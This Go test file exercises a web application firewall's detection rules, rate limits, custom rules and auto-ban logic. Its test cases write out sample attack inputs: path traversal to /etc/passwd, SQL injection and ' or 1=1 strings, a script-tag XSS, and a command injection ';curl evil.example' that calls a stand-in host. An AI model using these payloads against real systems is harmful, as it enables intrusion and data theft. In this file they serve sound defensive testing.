/*
Copyright (C) 2023-2026 QuantumNous

This program is free software: you can redistribute it and/or modify
it under the terms of the GNU Affero General Public License as
published by the Free Software Foundation, either version 3 of the
License, or (at your option) any later version.

This program is distributed in the hope that it will be useful,
but WITHOUT ANY WARRANTY; without even the implied warranty of
MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE. See the
GNU Affero General Public License for more details.

You should have received a copy of the GNU Affero General Public License
along with this program. If not, see <https://www.gnu.org/licenses/>.

For commercial licensing, please contact support@quantumnous.com
*/
package waf

import (
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/QuantumNous/new-api/setting/waf_setting"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func testRuntime(t *testing.T, mutate func(*Config)) *Runtime {
	t.Helper()
	config := Config{
		Enabled:          true,
		Mode:             ModeBlock,
		InspectBody:      true,
		BodyLimitBytes:   64 * 1024,
		BodyExcludePaths: splitLines(waf_setting.DefaultBodyExcludePaths),
		RateLimitCount:   3,
		RateLimitWindow:  time.Minute,
		ConcurrencyLimit: 2,
	}
	if mutate != nil {
		mutate(&config)
	}
	return Build(config)
}

func TestBuiltinRulesMatchHighConfidenceAttacks(t *testing.T) {
	runtime := testRuntime(t, nil)

	cases := []struct {
		name   string
		target string
		ua     string
		ip     string
		rule   string
	}{
		{name: "扫描器 UA", target: "/api/status", ua: "sqlmap/1.7", ip: "203.0.113.9", rule: RuleScannerUserAgent},
		{name: "敏感路径", target: "/wp-admin/index.php", ip: "203.0.113.9", rule: RuleProbePath},
		{name: "路径穿越", target: "/api/file?path=../../etc/passwd", ip: "203.0.113.9", rule: RulePathTraversal},
		{name: "SQL 注入", target: "/api/users?q=union+select+password+from+users", ip: "203.0.113.9", rule: RuleSQLInjection},
		{name: "XSS", target: "/api/users?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E", ip: "203.0.113.9", rule: RuleXSS},
		{name: "命令注入", target: "/api/run?cmd=;curl+evil.example", ip: "203.0.113.9", rule: RuleCommandInjection},
		{name: "IP 黑名单", target: "/api/status", ip: "198.51.100.7", rule: RuleIPBlacklist},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			run := runtime
			if tc.rule == RuleIPBlacklist {
				run = testRuntime(t, func(config *Config) {
					config.IPBlacklist = []string{"198.51.100.0/24"}
				})
			}
			req := httptest.NewRequest(http.MethodGet, tc.target, nil)
			if tc.ua != "" {
				req.Header.Set("User-Agent", tc.ua)
			}
			hit := run.EvaluateMeta(req, tc.ip)
			require.NotNil(t, hit, "命中应为 %s", tc.rule)
			assert.Equal(t, tc.rule, hit.RuleID)
			assert.Equal(t, ActionBlock, hit.Action)
			assert.Equal(t, StatusBlocked, hit.Status)
		})
	}
}

// 判定顺序：扫描器 UA 是最后的兜底规则，不能提前短路排在前面的高危载荷。
func TestBuiltinRuleOrderPrefersHighRiskFindings(t *testing.T) {
	runtime := testRuntime(t, nil)

	cases := []struct {
		name   string
		target string
		rule   string
	}{
		{name: "扫描器 UA 探测敏感路径", target: "/wp-admin/index.php", rule: RuleProbePath},
		{name: "扫描器 UA 携带路径穿越", target: "/api/file?path=../../etc/passwd", rule: RulePathTraversal},
		{name: "扫描器 UA 携带 SQL 注入", target: "/api/users?q=union+select+password+from+users", rule: RuleSQLInjection},
		{name: "扫描器 UA 携带 XSS", target: "/api/users?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E", rule: RuleXSS},
		{name: "扫描器 UA 携带命令注入", target: "/api/run?cmd=;curl+evil.example", rule: RuleCommandInjection},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			req := httptest.NewRequest(http.MethodGet, tc.target, nil)
			req.Header.Set("User-Agent", "sqlmap/1.7")
			hit := runtime.EvaluateMeta(req, "203.0.113.9")
			require.NotNil(t, hit)
			assert.Equal(t, tc.rule, hit.RuleID, "高危载荷应优先于扫描器 UA 定性")
		})
	}
}

func TestBuiltinRulesIgnoreLegitimateTraffic(t *testing.T) {
	runtime := testRuntime(t, nil)
	legitimate := []string{
		"/api/user/self",
		"/api/pricing?search=select+a+model",
		"/api/models?q=union+station",
		"/v1/chat/completions",
		"/api/log?group=default&q=hello",
	}
	for _, target := range legitimate {
		req := httptest.NewRequest(http.MethodGet, target, nil)
		req.Header.Set("User-Agent", "Mozilla/5.0 (compatible; new-api-console)")
		assert.Nil(t, runtime.EvaluateMeta(req, "203.0.113.9"), target)
	}
}

func TestShouldInspectBodySkipsRelayAndSensitiveFlows(t *testing.T) {
	runtime := testRuntime(t, nil)

	relay := httptest.NewRequest(http.MethodPost, "/v1/chat/completions", strings.NewReader(`{"prompt":"drop table users"}`))
	assert.False(t, runtime.ShouldInspectBody(relay), "中继正文不检测")

	login := httptest.NewRequest(http.MethodPost, "/api/user/login", strings.NewReader(`{"password":"' or 1=1"}`))
	assert.False(t, runtime.ShouldInspectBody(login), "登录口令是不透明字符串")

	control := httptest.NewRequest(http.MethodPost, "/api/user/manage", strings.NewReader(`{"name":"x"}`))
	assert.True(t, runtime.ShouldInspectBody(control))

	multipart := httptest.NewRequest(http.MethodPost, "/api/upload", strings.NewReader("--x"))
	multipart.Header.Set("Content-Type", "multipart/form-data; boundary=x")
	assert.False(t, runtime.ShouldInspectBody(multipart))

	compressed := httptest.NewRequest(http.MethodPost, "/api/user/manage", strings.NewReader("x"))
	compressed.Header.Set("Content-Encoding", "gzip")
	assert.False(t, runtime.ShouldInspectBody(compressed))

	get := httptest.NewRequest(http.MethodGet, "/api/user/manage", nil)
	assert.False(t, runtime.ShouldInspectBody(get))
}

func TestEvaluateBodyFindsControlPlaneInjection(t *testing.T) {
	runtime := testRuntime(t, nil)
	req := httptest.NewRequest(http.MethodPost, "/api/user/manage", strings.NewReader(""))
	body := []byte(`{"username":"admin' or 1=1 --"}`)
	hit := runtime.EvaluateBody(req, "203.0.113.9", body)
	require.NotNil(t, hit)
	assert.Equal(t, RuleSQLInjection, hit.RuleID)
	assert.Equal(t, "body", hit.Field)
}

func TestRateLimitAndConcurrency(t *testing.T) {
	runtime := testRuntime(t, func(config *Config) {
		config.Rules = map[string]bool{RuleRateLimit: true, RuleConcurrencyLimit: true}
	})
	now := time.Now()
	for range 3 {
		release, hit := runtime.Acquire("203.0.113.9", "/api/status", now)
		require.Nil(t, hit)
		release()
	}
	release, hit := runtime.Acquire("203.0.113.9", "/api/status", now)
	require.NotNil(t, hit)
	assert.Equal(t, RuleRateLimit, hit.RuleID)
	assert.Equal(t, StatusRateLimit, hit.Status)
	assert.Positive(t, hit.RetryAfter)
	release()

	nextWindow := now.Add(2 * time.Minute)
	release, hit = runtime.Acquire("203.0.113.9", "/api/status", nextWindow)
	require.Nil(t, hit)
	release()

	concurrencyRuntime := testRuntime(t, func(config *Config) {
		config.Rules = map[string]bool{RuleConcurrencyLimit: true}
		config.RateLimitCount = 1000
	})
	first, hit := concurrencyRuntime.Acquire("198.51.100.8", "/api/status", now)
	require.Nil(t, hit)
	second, hit := concurrencyRuntime.Acquire("198.51.100.8", "/api/status", now)
	require.Nil(t, hit)
	_, hit = concurrencyRuntime.Acquire("198.51.100.8", "/api/status", now)
	require.NotNil(t, hit)
	assert.Equal(t, RuleConcurrencyLimit, hit.RuleID)
	// 静态资源不占并发名额：浏览器首屏并行加载几十个 chunk 不该把自己拦掉。
	staticRelease, staticHit := concurrencyRuntime.Acquire("198.51.100.8", "/static/js/index.js", now)
	require.Nil(t, staticHit, "静态资源不参与并发限制")
	staticRelease()
	first()
	second()
	releaseThird, hit := concurrencyRuntime.Acquire("198.51.100.8", "/api/status", now)
	require.Nil(t, hit)
	releaseThird()
}

func TestCustomRules(t *testing.T) {
	runtime := testRuntime(t, func(config *Config) {
		config.CustomRules = []CustomRule{
			{
				Id:      "cr_path_ua",
				Name:    "非官方 SDK 调用 completions",
				Enabled: true,
				Action:  ActionBlock,
				Match:   "all",
				Methods: []string{http.MethodPost},
				Conditions: []Condition{
					{Field: ConditionFieldPath, Operator: OperatorPrefix, Value: "/v1/chat"},
					{Field: ConditionFieldUA, Operator: OperatorContains, Value: "python-requests"},
				},
			},
			{
				Id:      "cr_header",
				Name:    "异常 API Key 头",
				Enabled: true,
				Action:  ActionMonitor,
				Match:   "any",
				Conditions: []Condition{
					{Field: ConditionFieldHeader, Operator: OperatorEquals, Value: "stolen", HeaderName: "X-Api-Key"},
				},
			},
			{
				Id:      "cr_cidr",
				Name:    "测试网段",
				Enabled: true,
				Action:  ActionBlock,
				Match:   "any",
				Conditions: []Condition{
					{Field: ConditionFieldIP, Operator: OperatorCIDR, Value: "198.51.100.0/24"},
				},
			},
			{
				Id:      "cr_body",
				Name:    "正文黑词",
				Enabled: true,
				Action:  ActionBlock,
				Match:   "any",
				Conditions: []Condition{
					{Field: ConditionFieldBody, Operator: OperatorContains, Value: "forbidden-token"},
				},
			},
		}
	})

	req := httptest.NewRequest(http.MethodPost, "/v1/chat/completions", strings.NewReader(`{}`))
	req.Header.Set("User-Agent", "python-requests/2.31")
	hit := runtime.EvaluateMeta(req, "203.0.113.9")
	require.NotNil(t, hit)
	assert.Equal(t, "custom:cr_path_ua", hit.RuleID)

	get := httptest.NewRequest(http.MethodGet, "/v1/chat/completions", nil)
	get.Header.Set("User-Agent", "python-requests/2.31")
	assert.Nil(t, runtime.EvaluateMeta(get, "203.0.113.9"), "方法过滤应生效")

	header := httptest.NewRequest(http.MethodGet, "/api/status", nil)
	header.Header.Set("X-Api-Key", "stolen")
	hit = runtime.EvaluateMeta(header, "203.0.113.9")
	require.NotNil(t, hit)
	assert.Equal(t, ActionMonitor, hit.Action, "规则自身的 monitor 动作优先")

	cidr := httptest.NewRequest(http.MethodGet, "/api/status", nil)
	hit = runtime.EvaluateMeta(cidr, "198.51.100.23")
	require.NotNil(t, hit)
	assert.Equal(t, "custom:cr_cidr", hit.RuleID)

	bodyReq := httptest.NewRequest(http.MethodPost, "/api/user/manage", strings.NewReader(`{"bio":"forbidden-token"}`))
	hit = runtime.EvaluateBody(bodyReq, "203.0.113.9", []byte(`{"bio":"forbidden-token"}`))
	require.NotNil(t, hit)
	assert.Equal(t, "custom:cr_body", hit.RuleID)
	assert.Equal(t, "body", hit.Field)
}

func TestMonitorModeNeverBlocks(t *testing.T) {
	runtime := testRuntime(t, func(config *Config) {
		config.Mode = ModeMonitor
	})
	req := httptest.NewRequest(http.MethodGet, "/api/status", nil)
	req.Header.Set("User-Agent", "sqlmap/1.7")
	hit := runtime.EvaluateMeta(req, "203.0.113.9")
	require.NotNil(t, hit)
	assert.Equal(t, ActionMonitor, hit.Action)
}

func TestIPWhitelistAndPathExclusions(t *testing.T) {
	runtime := testRuntime(t, func(config *Config) {
		config.IPWhitelist = []string{"10.0.0.0/8"}
		config.ExcludePaths = []string{"/api/health"}
	})
	assert.True(t, runtime.IPWhitelisted("10.1.2.3"))
	assert.False(t, runtime.IPWhitelisted("203.0.113.9"))
	assert.True(t, runtime.PathExcluded("/api/health/live"))
	assert.False(t, runtime.PathExcluded("/api/user/self"))
}

func TestValidateCustomRules(t *testing.T) {
	valid := []CustomRule{
		{
			Name:    "有效规则",
			Enabled: true,
			Action:  ActionBlock,
			Match:   "any",
			Conditions: []Condition{
				{Field: ConditionFieldPath, Operator: OperatorRegex, Value: `^/v1/token/\d+/key$`},
			},
		},
	}
	assert.NoError(t, ValidateCustomRules(NormalizeCustomRules(valid)))

	invalid := []CustomRule{
		{
			Name:    "坏正则",
			Enabled: true,
			Action:  ActionBlock,
			Match:   "any",
			Conditions: []Condition{
				{Field: ConditionFieldPath, Operator: OperatorRegex, Value: `(`},
			},
		},
	}
	assert.Error(t, ValidateCustomRules(NormalizeCustomRules(invalid)))

	badCIDR := []CustomRule{
		{
			Name:    "坏网段",
			Enabled: true,
			Action:  ActionBlock,
			Match:   "any",
			Conditions: []Condition{
				{Field: ConditionFieldIP, Operator: OperatorCIDR, Value: "198.51.100.0/64"},
			},
		},
	}
	assert.Error(t, ValidateCustomRules(NormalizeCustomRules(badCIDR)))
}

func TestValidateIPListCanonicalizes(t *testing.T) {
	got, err := ValidateIPList([]string{"10.0.0.1", " 10.0.0.0/8 ", "::1", "10.0.0.1"})
	require.NoError(t, err)
	assert.Equal(t, []string{"10.0.0.1", "10.0.0.0/8", "::1"}, got)
	_, err = ValidateIPList([]string{"999.1.1.1"})
	assert.Error(t, err)
}

func TestResolveClientIP(t *testing.T) {
	// 同机 nginx：信任 nginx 覆盖写入的 X-Real-IP。
	assert.Equal(t, "203.0.113.7", ResolveClientIP("127.0.0.1:34567", "203.0.113.7", "127.0.0.1"))
	// 内网反代：同样信任 X-Real-IP。
	assert.Equal(t, "198.51.100.9", ResolveClientIP("10.0.0.5:8080", "198.51.100.9", "10.0.0.5"))
	// 公网直连：忽略可伪造的 X-Real-IP，使用 TCP 对端地址。
	assert.Equal(t, "192.0.2.44", ResolveClientIP("192.0.2.44:5555", "203.0.113.7", "192.0.2.44"))
	// 非法 X-Real-IP 回退到 gin 的解析结果。
	assert.Equal(t, "127.0.0.1", ResolveClientIP("127.0.0.1:1", "not-an-ip", "127.0.0.1"))
}

func TestNormalizeCustomRulesGeneratesID(t *testing.T) {
	rules := NormalizeCustomRules([]CustomRule{{
		Name:    "规则",
		Enabled: true,
		Conditions: []Condition{
			{Field: ConditionFieldPath, Operator: OperatorContains, Value: "/api"},
		},
	}})
	require.Len(t, rules, 1)
	assert.Regexp(t, `^cr_[0-9a-f]{12}$`, rules[0].Id)
	assert.Equal(t, ActionBlock, rules[0].Action)
	assert.Equal(t, "any", rules[0].Match)
}

func TestAutoBanTriggersAtThresholdAndExpires(t *testing.T) {
	runtime := testRuntime(t, func(config *Config) {
		config.BanEnabled = true
		config.BanThreshold = 3
		config.BanWindow = time.Minute
		config.BanDuration = time.Hour
		config.BanCCDuration = 10 * time.Minute
	})
	const ip = "203.0.113.61"
	now := time.Now()
	t.Cleanup(func() { runtime.ClearBans() })

	// CC 命中用单独的短时长封禁，不和攻击规则共用一小时的时长。
	until, banned := runtime.RecordAttack(ip, RuleRateLimit, "/api/status", now)
	assert.False(t, banned)
	until, banned = runtime.RecordAttack(ip, RuleConcurrencyLimit, "/api/status", now)
	assert.False(t, banned)
	until, banned = runtime.RecordAttack(ip, RuleRateLimit, "/api/status", now)
	require.True(t, banned, "第三次 CC 命中应触发封禁")
	assert.Equal(t, now.Add(10*time.Minute).Unix(), until.Unix())

	hit := runtime.CheckBan(ip, "/api/status", now)
	require.NotNil(t, hit)
	assert.Equal(t, RuleAutoBan, hit.RuleID)
	assert.Equal(t, StatusBlocked, hit.Status)
	assert.Equal(t, ActionBlock, hit.Action)
	assert.Positive(t, hit.RetryAfter)

	bans := runtime.Bans(now)
	require.Len(t, bans, 1)
	assert.Equal(t, ip, bans[0].Ip)
	assert.Equal(t, 3, bans[0].Hits)
	assert.EqualValues(t, 1, bans[0].Blocked)

	// 到期后自动失效，名单里不再残留。
	assert.Nil(t, runtime.CheckBan(ip, "/api/status", now.Add(11*time.Minute)))
	assert.Empty(t, runtime.Bans(now.Add(11*time.Minute)))

	// 攻击规则仍然按完整时长封禁。
	const attackIP = "203.0.113.63"
	for range 3 {
		until, banned = runtime.RecordAttack(attackIP, RuleScannerUserAgent, "/api/status", now)
	}
	require.True(t, banned)
	assert.Equal(t, now.Add(time.Hour).Unix(), until.Unix())
}

func TestAutoBanWindowResetsAndUnban(t *testing.T) {
	runtime := testRuntime(t, func(config *Config) {
		config.BanEnabled = true
		config.BanThreshold = 2
		config.BanWindow = time.Minute
		config.BanDuration = time.Hour
	})
	const ip = "203.0.113.62"
	now := time.Now()
	t.Cleanup(func() { runtime.ClearBans() })

	_, banned := runtime.RecordAttack(ip, RuleScannerUserAgent, "/api/status", now)
	require.False(t, banned)
	// 跨出计数窗口后重新计数，不应累计上一窗。
	_, banned = runtime.RecordAttack(ip, RuleScannerUserAgent, "/api/status", now.Add(2*time.Minute))
	assert.False(t, banned)
	_, banned = runtime.RecordAttack(ip, RuleScannerUserAgent, "/api/status", now.Add(2*time.Minute))
	require.True(t, banned)

	assert.True(t, runtime.Unban(ip))
	assert.False(t, runtime.Unban(ip), "重复解封应返回 false")
	assert.Nil(t, runtime.CheckBan(ip, "/api/status", now.Add(2*time.Minute)))
}

func TestAutoBanDisabledKeepsOnlyCounting(t *testing.T) {
	runtime := testRuntime(t, nil)
	const ip = "203.0.113.63"
	now := time.Now()

	for range 5 {
		_, banned := runtime.RecordAttack(ip, RuleScannerUserAgent, "/api/status", now)
		assert.False(t, banned)
	}
	assert.Nil(t, runtime.CheckBan(ip, "/api/status", now))
	assert.Empty(t, runtime.Bans(now))
}
